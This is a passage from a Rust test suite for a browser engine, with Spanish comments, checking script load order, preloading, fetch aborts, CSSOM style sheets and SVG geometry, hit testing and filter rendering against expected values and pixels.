    assert!(fills(&t.paint(), GREEN).iter().any(|r| r.h == 20.0));
    // Un `import()` posterior va por la misma red y no reabre la carga.
    t.js("import('./tarde.js').then(m => document.title = m.default)");
    t.tick(20);
    t.settle();
    assert_eq!(t.host.titles.last().map(String::as_str), Some("tarde"), "{:?} {:?}", t.errors(), t.urls());
}

/// Los scripts y modulos grandes se compilan en otro hilo: el orden, los errores y la carga son
/// los mismos que con los pequenos.
#[test]
fn large_scripts_compiled_off_thread_keep_order() {
    // Relleno con funciones que solo se llaman despues, para que haya compilacion aplazada.
    let pad = |name: &str| (0..80).map(|i| format!("function {name}{i}(a) {{ /* {} */ return a + {i}; }}\n", "x".repeat(40))).collect::<String>();
    let mut t = Test::scripted();
    t.resource(
        "https://example.test/dir/b.js",
        "text/javascript",
        pad("b") + "console.log('bloqueante ' + document.getElementsByTagName('p').length + ' ' + b79(1))",
    );
    t.resource("https://example.test/dir/d.js", "text/javascript", pad("d") + "console.log('diferido ' + document.readyState)");
    t.resource("https://example.test/dir/a.js", "text/javascript", pad("a") + "window.asincrono = a3(1)");
    t.resource("https://example.test/dir/e.js", "text/javascript", pad("e") + "\nlet = ;");
    t.resource("https://example.test/dir/m.js", "text/javascript", pad("m") + "import { v } from './n.js'; console.log('m ' + v + ' ' + m10(0));");
    t.resource("https://example.test/dir/n.js", "text/javascript", pad("n") + "export const v = n5(1);");
    t.resource("https://example.test/dir/tarde.js", "text/javascript", pad("t") + "export default 'tarde ' + t2(0);");
    t.load(
        "<!DOCTYPE html><script>document.addEventListener('DOMContentLoaded', () => console.log('DCL')); addEventListener('load', () => console.log('load'));</script>
         <script defer src=d.js></script><script async src=a.js></script><script type=module src=m.js></script><p>uno</p><script src=b.js></script>
         <script src=e.js onerror=\"console.log('no es error de red')\"></script><p>dos</p>",
    );
    t.tick(20);
    assert_eq!(t.logs(), ["bloqueante 1 80", "diferido interactive", "m 6 10", "DCL", "load"]);
    assert_eq!(t.js("String(window.asincrono)"), "4");
    let errors = t.errors();
    assert!(errors.len() == 1 && errors[0].contains("SyntaxError"), "{errors:?}");
    t.js("import('./tarde.js').then(m => document.title = m.default)");
    t.tick(20);
    t.settle();
    assert_eq!(t.host.titles.last().map(String::as_str), Some("tarde 2"));
}

/// Las bibliotecas de CSS en JavaScript insertan un `<style>` vacio y le anaden reglas en el acto.
#[test]
fn style_sheets_exist_as_soon_as_they_are_inserted() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><style id=v></style><div id=a></div><div id=b></div><script>
        v.sheet.insertRule('#b{height:12px}', 0);
        const s = document.createElement('style'); s.append(''); document.head.append(s);
        for (const [i, r] of ['#a{height:10px}', '#a{width:70px}'].entries()) s.sheet.insertRule(r, i);
        console.log(s.sheet.cssRules.length + ' ' + a.offsetHeight + ' ' + [...document.styleSheets].some(x => x.ownerNode === s));</script>"
            .replace("v.sheet", "document.getElementById('v').sheet")
            .replace("a.offset", "document.getElementById('a').offset")
            .as_str(),
    );
    assert_eq!(t.logs(), ["2 10 true"]);
    t.tick(20);
    // Las reglas sobreviven al repaso posterior de los elementos insertados.
    assert_eq!((t.rect("a")[2], t.rect("a")[3], t.rect("b")[3]), (70.0, 10.0, 12.0));
    // Cambiar el texto rehace la hoja.
    t.js("document.head.lastElementChild.textContent = '#a{height:30px}'");
    assert_eq!(t.rect("a")[3], 30.0);
    t.js("document.head.lastElementChild.remove()");
    assert_eq!(t.rect("a")[3], 0.0);
}

/// Regresion (logotipo de Twitch, styled-components): `fill` y `stroke` insertados con
/// `insertRule` o `replaceSync` cuentan igual que en una hoja, y `cssText` los da con su nombre.
#[test]
fn svg_properties_from_insert_rule_apply() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style id=v></style><svg id=s width=10 height=10><rect id=r width=10 height=10 /><circle id=c r=4 /></svg><script>
        const v = document.getElementById('v').sheet;
        v.insertRule('#s{fill:currentColor;color:rgb(145, 71, 255)}', 0);
        v.insertRule('#c{stroke:rgb(0, 0, 255);stroke-width:2px}', 1);
        const k = new CSSStyleSheet(); k.replaceSync('#r{fill:rgb(0, 128, 0)}'); document.adoptedStyleSheets = [k];
        console.log(v.cssRules[0].cssText + ' | ' + k.cssRules[0].cssText);</script>",
    );
    assert_eq!(t.logs(), ["#s { fill: currentcolor; color: rgb(145, 71, 255); } | #r { fill: rgb(0, 128, 0); }"]);
    let fill = |t: &mut Test, id: &str| t.js(&format!("getComputedStyle(document.getElementById('{id}')).fill"));
    assert_eq!(fill(&mut t, "s"), "rgb(145, 71, 255)");
    assert_eq!(fill(&mut t, "r"), "rgb(0, 128, 0)");
    assert_eq!(fill(&mut t, "c"), "rgb(145, 71, 255)", "hereda del <svg>");
    assert_eq!(t.js("getComputedStyle(document.getElementById('c')).stroke"), "rgb(0, 0, 255)");
}

#[test]
fn accordion_rows_collapse_with_a_transition() {
    // La transicion empieza con el reloj real (el del documento) y `tick` suma el tiempo real
    // pasado: con 0,1 s, una prueba sin turno un rato con el equipo cargado la encontraba ya
    // acabada. Con 10 s queda a medias igual, y los `tick` largos solo adelantan el reloj.
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>body{margin:0} .t{display:grid;grid-template-rows:1fr;transition:grid-template-rows 10s;align-items:baseline;width:100cqw} .c .t{grid-template-rows:0fr} .t>div{overflow:hidden}</style><div id=a><div class=t id=p><div id=q><div style='height:200px'></div></div></div></div><div id=z>z</div>");
    assert_eq!(t.rect("p")[3], 200.0);
    t.js("a.className = 'c'");
    t.tick(20).tick(50);
    let h = t.rect("p")[3];
    assert!(h > 0.0 && h < 200.0, "{h}");
    t.tick(20_000).tick(400);
    assert_eq!(t.js("getComputedStyle(p).gridTemplateRows + '|' + p.offsetHeight + '|' + z.offsetTop"), "0px|0|0");
    t.js("a.className = ''");
    t.tick(20).tick(20_000);
    assert_eq!(t.js("getComputedStyle(p).gridTemplateRows + '|' + p.offsetHeight + '|' + z.offsetTop"), "200px|200|200");
}

/// Con la pagina quieta se recoge la basura sin que nadie lo pida, y una pagina pequena no
/// programa nada.
#[test]
fn script_heap_is_collected_when_the_page_settles() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>var vivo = []; for (let i = 0; i < 90000; i++) vivo.push({ i }); var r = new WeakRef({ a: 1 });</script>");
    assert_eq!(t.js("typeof r.deref()"), "object");
    for _ in 0..8 {
        t.tick(1000);
    }
    assert_eq!(t.js("typeof r.deref() + '|' + vivo.length + '|' + vivo[89999].i"), "undefined|90000|89999");
    // Con la pagina ya cargada: asi no la alcanza la primera recogida normal del arranque, que llega
    // antes o despues segun lo que ocupe la ventana.
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html>");
    t.js("var r = new WeakRef({ a: 1 }); ''");
    for _ in 0..8 {
        t.tick(1000);
    }
    assert_eq!(t.js("typeof r.deref()"), "object");
}

/// Mientras el parser espera a un script, lo que viene detras ya se esta pidiendo; cuando el
/// parser llega, usa esas respuestas sin pedir nada otra vez.
#[test]
fn blocked_parser_preloads_what_follows() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/a.js", "text/javascript", "console.log('a ' + document.styleSheets.length)");
    t.resource("https://example.test/dir/b.css", "text/css", "#p { color: rgb(0, 128, 0) }");
    t.resource("https://example.test/dir/c.js", "text/javascript", "console.log('c')");
    t.resource("https://example.test/dir/d.png", "image/png", png(2, 2, [0, 0, 255, 255]));
    t.page.load_document(&mut t.host, &head("https://example.test/dir/page.html", "text/html; charset=utf-8"), t.script.clone());
    t.page.document_data(&mut t.host, b"<!DOCTYPE html><script src=a.js></script><!-- <img src=no.png> --><link rel=stylesheet href=b.css>");
    t.page.document_data(&mut t.host, b"<script src=c.js></script><p id=p>x</p><img src='d.png#f' id=i>");
    let urls = t.urls();
    assert_eq!(urls, ["https://example.test/dir/a.js", "https://example.test/dir/b.css", "https://example.test/dir/c.js", "https://example.test/dir/d.png"]);
    t.page.document_end(&mut t.host, false);
    t.settle();
    // Cada recurso se pidio una sola vez y el orden de ejecucion es el de siempre.
    assert_eq!(t.urls().len(), 4, "{:?}", t.host.requests);
    assert_eq!(t.logs(), ["a 0", "c"]);
    assert_eq!(t.style("p", "color"), "rgb(0, 128, 0)");
    assert_eq!(t.rect("i")[2], 2.0);
    assert_eq!(t.host.states.last(), Some(&LoadState::Complete));
}

/// Una pagina con mas de cien scripts seguidos: todos salen a la vez, no de uno en uno segun
/// llega el parser.
#[test]
fn blocked_parser_preloads_a_long_run_of_scripts() {
    let mut t = Test::scripted();
    t.page.load_document(&mut t.host, &head("https://example.test/dir/page.html", "text/html; charset=utf-8"), t.script.clone());
    let html: String = (0..150).map(|i| format!("<script src=s{i}.js></script>")).collect();
    t.page.document_data(&mut t.host, format!("<!DOCTYPE html>{html}").as_bytes());
    assert_eq!(t.urls().len(), 150);
}

/// Muchos scripts que se resuelven en el acto (aqui `data:`; en una pagina real, los que ya habian
/// llegado adelantados): cada uno pide el siguiente y siguen todos sin esperar a otra actividad.
#[test]
fn a_long_run_of_ready_scripts_does_not_stall_the_parser() {
    let mut t = Test::scripted();
    t.page.load_document(&mut t.host, &head("https://example.test/dir/page.html", "text/html; charset=utf-8"), t.script.clone());
    let scripts = "<script src='data:text/javascript,n++'></script>".repeat(1000);
    let html = format!("<!DOCTYPE html><script>var n = 0</script>{scripts}<script>console.log(n)</script>");
    t.page.document_data(&mut t.host, html.as_bytes());
    t.page.document_end(&mut t.host, false);
    // Sin mas sucesos que los despertares que pida la pagina.
    let mut wakes = 0;
    while t.page.tick(&mut t.host, t.now).is_some_and(|at| at <= t.now) {
        wakes += 1;
        assert!(wakes < 1000, "la pagina no se aquieta");
    }
    assert_eq!(t.logs(), ["1000"]);
}

/// Abortar deja sitio entre las peticiones en curso: las que esperaban turno salen sin que tenga
/// que terminar otra, y las abortadas en la espera no llegan a salir.
#[test]
fn aborting_fetches_starts_the_queued_ones() {
    let mut t = Test::scripted();
    t.page.load_document(&mut t.host, &head("https://example.test/dir/page.html", "text/html; charset=utf-8"), t.script.clone());
    t.page.document_data(
        &mut t.host,
        b"<!DOCTYPE html><script>const running = new AbortController(), waiting = new AbortController();\
          for (let i = 0; i < 192; i++) fetch('a' + i, { signal: running.signal }).catch(() => {});\
          fetch('dropped', { signal: waiting.signal }).catch(() => {});\
          fetch('queued').catch(() => {});\
          setTimeout(() => { waiting.abort(); running.abort(); }, 1);</script>",
    );
    t.page.document_end(&mut t.host, false);
    t.tick(0);
    let sent = |t: &Test, end: &str| t.urls().iter().any(|u| u.ends_with(end));
    assert!(!sent(&t, "/queued") && !sent(&t, "/dropped"), "{:?}", t.urls());
    t.tick(5);
    assert!(sent(&t, "/queued"), "{:?}", t.urls());
    assert!(!sent(&t, "/dropped"), "{:?}", t.urls());
}

/// Cache de ida y vuelta: `pagehide` y `pageshow` con `persisted`, y lo que la impide.
#[test]
fn freeze_and_thaw_fire_page_transition_events() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>addEventListener('pagehide', e => console.log('hide ' + e.persisted)); addEventListener('pageshow', e => console.log('show ' + e.persisted)); var n = 0; setInterval(() => n++, 10);</script><p>x</p>");
    assert_eq!(t.logs(), ["show false"]);
    assert!(t.page.freeze(&mut t.host));
    t.page.thaw(&mut t.host);
    assert_eq!(t.logs(), ["show false", "hide true", "show true"]);
    // Con un oyente de `unload`, o con una peticion en curso, no se puede.
    t.js("addEventListener('unload', () => {})");
    assert!(!t.page.freeze(&mut t.host));
    let mut t = Test::scripted();
    t.page.load_document(&mut t.host, &head("https://example.test/dir/page.html", "text/html; charset=utf-8"), t.script.clone());
    t.page.document_data(&mut t.host, b"<!DOCTYPE html><script>fetch('lenta')</script>");
    t.page.document_end(&mut t.host, false);
    t.tick(10);
    assert!(t.urls().contains(&"https://example.test/dir/lenta"));
    assert!(!t.page.freeze(&mut t.host));
}

/// `StyleSheet.media` y `CSSMediaRule.media` son `MediaList` (las bibliotecas leen `mediaText`).
#[test]
fn media_lists_of_sheets_and_rules() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style media='screen, (min-width: 10px) and (max-width: 2000px)'>@media print, (hover: hover) { p { color: red } } div { top: 0 }</style><body>");
    let r = t.js("const s = document.styleSheets[0], m = s.media, r = s.cssRules[0].media; [m instanceof MediaList, m.length, m.mediaText, m.item(1), m.item(5), r.mediaText, r.length, [...r].join('|'), String(r), s.media === m].join(';')");
    assert_eq!(
        r,
        "true;2;screen, (min-width: 10px) and (max-width: 2000px);(min-width: 10px) and (max-width: 2000px);;print, (hover: hover);2;print|(hover: hover);print, (hover: hover);true"
    );
}

/// `fill`, `stroke` y compania desde los scripts: se pintan y `getComputedStyle` los da como en
/// los demas navegadores (las graficas de D3 y similares los ponen asi).
#[test]
fn svg_paint_properties_through_the_cssom() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><style>.b{fill:blue}</style><svg width=300 height=100><rect id=a width=80 height=80 /><rect id=b class=b x=100 width=80 height=80 /><rect id=c x=200 width=80 height=80 style='opacity:1' /></svg>");
    t.js("const a = document.getElementById('a'), c = document.getElementById('c'); a.style.fill = 'red'; c.style.setProperty('stroke', 'lime'); c.style.strokeWidth = '4px'; c.setAttribute('style', c.getAttribute('style') + ';fill:#008000'); c.style.opacity = '0.5'; 0");
    let r = t.js("const g = id => getComputedStyle(document.getElementById(id)); [g('a').fill, g('b').fill, g('c').fill, g('c').stroke, g('c').strokeWidth, g('a').stroke, a.style.fill, a.style.cssText, c.style.getPropertyValue('fill'), c.style.length].join(' | ')");
    assert_eq!(r, "rgb(255, 0, 0) | rgb(0, 0, 255) | rgb(0, 128, 0) | rgb(0, 255, 0) | 4px | none | red | fill: red; | rgb(0, 128, 0) | 4");
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 40, 40), pixel(&px, W, 140, 40)), ((255, 0, 0), (0, 0, 255)), "el relleno puesto por script se pinta");
    t.js("a.style.removeProperty('fill'); 0");
    assert_eq!(t.js("getComputedStyle(a).fill + ' ' + a.style.cssText.length"), "rgb(0, 0, 0) 0");
}

#[test]
fn svg_geometry_for_scripts() {
    // Graficas y animaciones miden con `getBBox` y recorren trazados con `getPointAtLength`.
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><svg id=s width=200 height=100 viewBox='0 0 400 200'><g id=g transform='translate(10,20)'><rect id=r x=10 y=5 width=50% height=30 /><circle id=c cx=100 cy=100 r=10 transform='scale(2)'/></g><path id=p d='M0 0 L30 40 L30 0'/><path id=q d='M0 0 Q 50 100 100 0'/><g id=e></g></svg>");
    let r = t.js("const b = id => { const r = document.getElementById(id).getBBox(); return [r.x, r.y, r.width, r.height].map(v => Math.round(v * 100) / 100).join(','); }; [b('r'), b('c'), b('g'), b('q'), b('e')].join(' | ')");
    assert_eq!(r, "10,5,200,30 | 90,90,20,20 | 10,5,210,215 | 0,0,100,50 | 0,0,0,0");
    let r = t.js("const p = document.getElementById('p'), q = document.getElementById('q'); const pt = p.getPointAtLength(60), end = p.getPointAtLength(1e9); [p.getTotalLength(), pt.x, pt.y, end.x + ':' + end.y, typeof pt.matrixTransform, Math.abs(q.getTotalLength() - 147.89) < 0.3].join(' ')");
    assert_eq!(r, "90 30 30 30:0 function true");
    let r =
        t.js("const vb = document.getElementById('s').viewBox; [vb.baseVal.width, vb.animVal.height, vb === s.viewBox, vb.baseVal === vb.baseVal].join(' ')");
    assert_eq!(r, "400 200 true true");
    t.js("s.viewBox.baseVal.x = 5; 0");
    assert_eq!(t.js("s.getAttribute('viewBox') + ' ' + document.getElementById('r').getBBox().width"), "5 0 400 200 200");
    assert_eq!(t.js("try { s.viewBox.animVal.x = 1; 'no' } catch (e) { e.name }"), "NoModificationAllowedError");
}

/// `isPointInFill` e `isPointInStroke` como Chrome 159: unidades de usuario, el borde cuenta y el
/// trazo es el que se pintaria (grosor, guiones, extremos), se pinte o no.
#[test]
fn svg_hit_testing_for_scripts() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg id=s width=300 height=200><rect id=r x=10 y=10 width=30 height=20 stroke-width=4 />\
         <circle id=c cx=100 cy=50 r=20 /><path id=p d='M0 0 L50 0 L50 50 L0 50 Z M10 10 L40 10 L40 40 L10 40 Z' fill-rule=evenodd />\
         <polygon id=g points='0 0 10 0 10 10' /><line id=d x2=100 stroke-width=4 stroke-dasharray=10 />\
         <line id=k x1=10 x2=20 stroke-width=4 stroke-linecap=square /><rect id=n width=10 height=10 display=none />\
         <rect id=z x=10 y=10 width=10 height=10 stroke=red stroke-width=4 vector-effect=non-scaling-stroke transform='scale(10)' />\
         <path id=o d='M0 50 Q5 70 10 50' /></svg>",
    );
    t.js(
        "const hits = (id, list) => list.map(([x, y]) => { const e = document.getElementById(id); return +e.isPointInFill({ x, y }) + '' + +e.isPointInStroke({ x, y }); }).join(' '); 0",
    );
    for (id, points, want) in [
        ("r", "[[11,11],[9,11],[8,11],[25,20],[41,20],[43,20],[10,10]]", "11 01 01 10 01 00 11"),
        ("c", "[[100,50],[120,50],[121,50],[117,50],[78,50]]", "10 11 00 10 00"),
        ("p", "[[5,5],[20,20],[10,20],[50,25],[51,25]]", "10 00 11 11 00"),
        ("g", "[[8,2],[2,8],[5,5]]", "10 00 11"),
        ("d", "[[5,0],[15,0]]", "01 00"),
        ("k", "[[9,0],[22.5,0]]", "01 00"),
        ("n", "[[2,2]]", "00"),
        ("z", "[[9,15],[9.9,15]]", "00 01"),
        // El lado con el que se cierra un trazado abierto tambien es borde del relleno.
        ("o", "[[5,50],[5,49]]", "10 00"),
    ] {
        assert_eq!(t.js(&format!("hits('{id}', {points})")), want, "{id}");
    }
    let r = t.js("const why = f => { try { return f(); } catch (e) { return e.name + ': ' + e.message; } };
         const q = document.getElementById('r'), out = document.createElementNS('http://www.w3.org/2000/svg', 'rect');
         out.setAttribute('width', 10); out.setAttribute('height', 10);
         [q.isPointInFill(), q.isPointInFill(null), q.isPointInFill({ x: NaN }), out.isPointInFill({ x: 1, y: 1 }), why(() => q.isPointInStroke(1))].join()");
    assert_eq!(
        r,
        "false,false,false,false,TypeError: Failed to execute 'isPointInStroke' on 'SVGGeometryElement': The provided value is not of type 'DOMPointInit'."
    );
}

/// El contorno de un circulo empieza a las 3 y gira hacia abajo, como manda la norma, y los
/// errores de las medidas son los de Chrome.
#[test]
fn svg_lengths_start_where_the_standard_says() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><svg id=s width=200 height=200><circle id=c cx=50 cy=50 r=30 /><ellipse id=e cx=60 cy=60 rx=40 ry=20 /><path id=p d='' /><line id=l x2=30 y2=40 /></svg>");
    let r = t.js(
        "const at = (id, f) => { const e = document.getElementById(id), p = e.getPointAtLength(e.getTotalLength() * f); return Math.round(p.x) + ':' + Math.round(p.y); };
         ['c', 'e'].map(id => [0, 0.25, 0.5, 0.75].map(f => at(id, f)).join(' ')).join(' | ') + ' | ' + at('l', -1) + ' ' + Object.prototype.toString.call(c.getPointAtLength(0))",
    );
    assert_eq!(r, "80:50 50:80 20:50 50:20 | 100:60 60:80 20:60 60:40 | 0:0 [object SVGPoint]");
    let r = t.js("const why = f => { try { return f(); } catch (e) { return e.name + ': ' + e.message; } };
         const out = document.createElementNS('http://www.w3.org/2000/svg', 'line');
         [why(() => p.getPointAtLength(1)), why(() => out.getTotalLength()), why(() => out.getPointAtLength(1))].join('\\n')");
    assert_eq!(
        r,
        "InvalidStateError: Failed to execute 'getPointAtLength' on 'SVGGeometryElement': The element's path is empty.\n\
         InvalidStateError: Failed to execute 'getTotalLength' on 'SVGGeometryElement': This element is non-rendered element.\n\
         InvalidStateError: Failed to execute 'getPointAtLength' on 'SVGGeometryElement': The element is in an inactive document."
    );
}

/// Las listas y los tipos de SVG estan unidos a lo que se pinta: cambiar un punto, una
/// transformacion o el `viewBox` desde un guion repinta.
#[test]
fn svg_live_values_repaint() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg id=s width=200 height=100><polygon id=g fill=red points='0 0 20 0 20 20 0 20' />\
         <rect id=r fill=blue y=40 width=20 height=20 transform='translate(0 0)' /></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 60, 10), pixel(&px, W, 60, 50)), ((255, 255, 255), (255, 255, 255)));
    t.js("g.points[1].x = 80; g.points[2].x = 80; r.transform.baseVal[0].matrix.e = 50; 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 60, 10), pixel(&px, W, 60, 50)), ((255, 0, 0), (0, 0, 255)));
    assert_eq!(
        t.js("const b = g.getBBox(); [b.width, b.height, Object.prototype.toString.call(b), Object.prototype.toString.call(g.getCTM())].join()"),
        "80,20,[object SVGRect],[object SVGMatrix]"
    );
    t.js("s.setAttribute('viewBox', '0 0 200 100'); s.viewBox.baseVal.x = -100; 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 60, 10), pixel(&px, W, 160, 10)), ((255, 255, 255), (255, 0, 0)));
}

/// Cambiar desde un guion un atributo de filtro o de marcador repinta.
#[test]
fn svg_filter_and_marker_values_repaint() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=100><filter id=f x=0 y=0 width=10 height=10><feOffset id=o dx=0 result=m />\
         <feColorMatrix id=c values='1 0 0 0 0  0 1 0 0 0  0 0 1 0 0  0 0 0 1 0' color-interpolation-filters=sRGB /></filter>\
         <rect width=20 height=20 fill=red filter='url(#f)' />\
         <marker id=k markerWidth=40 markerHeight=10 markerUnits=userSpaceOnUse orient=0 overflow=visible><rect width=40 height=4 fill=blue /></marker>\
         <path d='M100 40 h1' marker-start='url(#k)' /></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 10, 10), pixel(&px, W, 110, 42), pixel(&px, W, 98, 60)), ((255, 0, 0), (0, 0, 255), (255, 255, 255)));
    t.js("o.dx.baseVal = 50; c.values.baseVal[0].value = 0; c.values.baseVal[6].value = 1; c.values.baseVal[5].value = 1; k.orientAngle.baseVal.value = 90; 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 10, 10), pixel(&px, W, 60, 10)), ((255, 255, 255), (0, 255, 0)));
    assert_eq!((pixel(&px, W, 110, 42), pixel(&px, W, 98, 60)), ((255, 255, 255), (0, 0, 255)));
}

/// `feImage` (un elemento del documento o una imagen) y `feTile` pintan como en Chrome 159, y
/// cambiar sus atributos repinta.
#[test]
fn svg_image_and_tile_filters() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/azul.png", "image/png", png(4, 4, [0, 0, 255, 255]));
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=100 style='display:block'><defs><rect id=r x=5 y=5 width=20 height=10 fill=red />\
         <g transform='translate(50,50)' fill=lime><g id=g><rect x=1 y=1 width=9 height=9 /></g></g></defs>\
         <filter id=a><feImage id=i href='#r' /></filter><filter id=b filterUnits=userSpaceOnUse x=0 y=0 width=200 height=100>\
         <feFlood id=fl flood-color=blue x=40 y=40 width=5 height=5 /><feTile id=tt x=100 y=40 width=40 height=40 /></filter>\
         <filter id=c><feImage id=u href=azul.png /></filter>\
         <rect x=40 y=40 width=40 height=40 filter='url(#a)' /><rect x=100 y=40 width=40 height=40 filter='url(#b)' />\
         <rect x=150 y=40 width=40 height=40 filter='url(#c)' /></svg>\
         <div style='width:40px;height:40px;background:black;filter:url(#c)'></div>",
    );
    t.settle();
    let px = raster(&t.paint(), W, H);
    let at = |px: &[u8], x, y| pixel(px, W, x, y);
    // El elemento citado sale desde la esquina de la subregion (36, 36).
    assert_eq!((at(&px, 45, 45), at(&px, 38, 38), at(&px, 70, 70)), ((255, 0, 0), (255, 255, 255), (255, 255, 255)));
    // El cuadro de 5 x 5, repetido por la subregion del mosaico y solo por ella.
    assert_eq!((at(&px, 101, 41), at(&px, 138, 78), at(&px, 98, 60), at(&px, 120, 82)), ((0, 0, 255), (0, 0, 255), (255, 255, 255), (255, 255, 255)));
    // La imagen, ajustada a la region (48 px de lado desde 146, 36), en SVG y en un elemento HTML.
    assert_eq!((at(&px, 170, 60), at(&px, 20, 120)), ((0, 0, 255), (0, 0, 255)));
    // El grupo citado hereda de sus antepasados, pero no sus transformaciones.
    t.js("i.href.baseVal = '#g'; i.setAttribute('x', 70); i.setAttribute('y', 36); fl.setAttribute('flood-color', 'red'); \
          tt.width.baseVal.value = 20; u.setAttribute('href', '#r'); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((at(&px, 75, 41), at(&px, 45, 45)), ((0, 255, 0), (255, 255, 255)));
    assert_eq!((at(&px, 110, 60), at(&px, 130, 60)), ((255, 0, 0), (255, 255, 255)));
    assert_eq!((at(&px, 155, 45), at(&px, 170, 60)), ((255, 0, 0), (255, 255, 255)));
}

/// `feTurbulence` da el ruido de la norma (los pixeles de Chrome 159, con dos niveles de margen) y
/// `feDisplacementMap` mueve lo que dice su mapa, salvo que salga de algo que la pagina no lee.
#[test]
fn svg_noise_and_displacement_filters() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/azul.png", "image/png", png(4, 4, [0, 0, 255, 255]));
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=200 color-interpolation-filters=sRGB><filter id=n filterUnits=userSpaceOnUse x=0 y=0 width=100 height=100>\
         <feTurbulence id=tu type=fractalNoise baseFrequency=0.05 /></filter>\
         <filter id=d filterUnits=userSpaceOnUse x=0 y=0 width=200 height=200><feFlood flood-color='rgb(255,0,128)' result=m />\
         <feDisplacementMap id=dm in=SourceGraphic in2=m scale=10 xChannelSelector=R yChannelSelector=G /></filter>\
         <rect width=100 height=100 filter='url(#n)' /><g id=grp filter='url(#d)'><rect x=110 y=10 width=20 height=20 fill=blue /></g></svg>",
    );
    let first = raster(&t.paint(), W, H);
    let near = |x, y, want: (u8, u8, u8)| {
        let got = pixel(&first, W, x, y);
        assert!(got.0.abs_diff(want.0) <= 2 && got.1.abs_diff(want.1) <= 2 && got.2.abs_diff(want.2) <= 2, "({x}, {y}): {got:?} por {want:?}");
    };
    // Sobre blanco: (134, 69, 137, 78) y (138, 127, 102, 122) sin premultiplicar.
    near(10, 10, (218, 198, 219));
    near(37, 53, (199, 194, 182));
    // El rojo entero mueve 5 a la derecha de donde se lee, y el verde a cero, 5 hacia arriba.
    let at = |px: &[u8], x, y| pixel(px, W, x, y);
    let blue = (0, 0, 255);
    let white = (255, 255, 255);
    assert_eq!((at(&first, 106, 16), at(&first, 124, 34), at(&first, 128, 16), at(&first, 106, 8)), (blue, blue, white, white));
    // Cambiar la escala repinta. Con el mapa sacado de la propia fuente tambien se mueve: donde
    // hay cuadro se lee 20 mas alla, y donde no, 20 mas aca...
    t.js("dm.scale.baseVal = 40; dm.in2.baseVal = 'SourceGraphic'; dm.xChannelSelector.baseVal = SVGFEDisplacementMapElement.SVG_CHANNEL_B; \
          dm.yChannelSelector.baseVal = SVGFEDisplacementMapElement.SVG_CHANNEL_A; tu.seed.baseVal = 7; 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((at(&px, 140, 40), at(&px, 115, 15)), (blue, white));
    assert_ne!(at(&px, 10, 10), at(&first, 10, 10));
    // ...salvo que la fuente lleve una imagen, que podria ser de otro origen: pasa sin mover.
    t.js("const i = document.createElementNS('http://www.w3.org/2000/svg', 'image'); i.setAttribute('width', 1); i.setAttribute('height', 1); \
          i.setAttribute('href', 'azul.png'); grp.append(i); 0");
    t.settle();
    let px = raster(&t.paint(), W, H);
    assert_eq!((at(&px, 140, 40), at(&px, 115, 15)), (white, blue));
}

/// `feConvolveMatrix` como en Chrome 159: el nucleo girado, los bordes de la subregion y el
/// `preserveAlpha`; con atributos que no casan no pinta nada.
#[test]
fn svg_convolution_filter() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=100 height=100><filter id=f color-interpolation-filters=sRGB filterUnits=userSpaceOnUse x=0 y=0 width=100 height=100>\
         <feConvolveMatrix id=c kernelMatrix='0 0 0 0 0 1 0 0 0' /></filter>\
         <g filter='url(#f)'><rect x=30 y=30 width=20 height=20 fill=red /></g></svg>",
    );
    let at = |px: &[u8], x| pixel(px, W, x, 40);
    let (red, white) = ((255, 0, 0), (255, 255, 255));
    // El coeficiente a la derecha del centro lee, girado, el pixel de la izquierda.
    let px = raster(&t.paint(), W, H);
    assert_eq!((at(&px, 30), at(&px, 31), at(&px, 50)), (white, red, red));
    t.js("c.kernelMatrix.baseVal.initialize(document.querySelector('svg').createSVGNumber()); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((at(&px, 31), at(&px, 40)), (white, white), "con un coeficiente no hay nucleo de 3 x 3");
    // Una fila de cinco que promedia: en el borde del cuadro, tres de cinco.
    t.js("c.setAttribute('order', '5 1'); c.setAttribute('kernelMatrix', '1 1 1 1 1'); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((at(&px, 30), at(&px, 40)), ((255, 102, 102), red));
    // Con `none`, el borde de la subregion no corta lo que se lee; con `duplicate`, se repite.
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=100 height=100><filter id=f color-interpolation-filters=sRGB filterUnits=userSpaceOnUse x=0 y=0 width=100 height=100>\
         <feConvolveMatrix id=c order='21 1' kernelMatrix='1 1 1 1 1 1 1 1 1 1 1 1 1 1 1 1 1 1 1 1 1' edgeMode=none x=30 width=20 /></filter>\
         <g filter='url(#f)'><rect x=30 y=30 width=20 height=20 fill=red /><rect x=50 y=30 width=20 height=20 fill=blue /></g></svg>",
    );
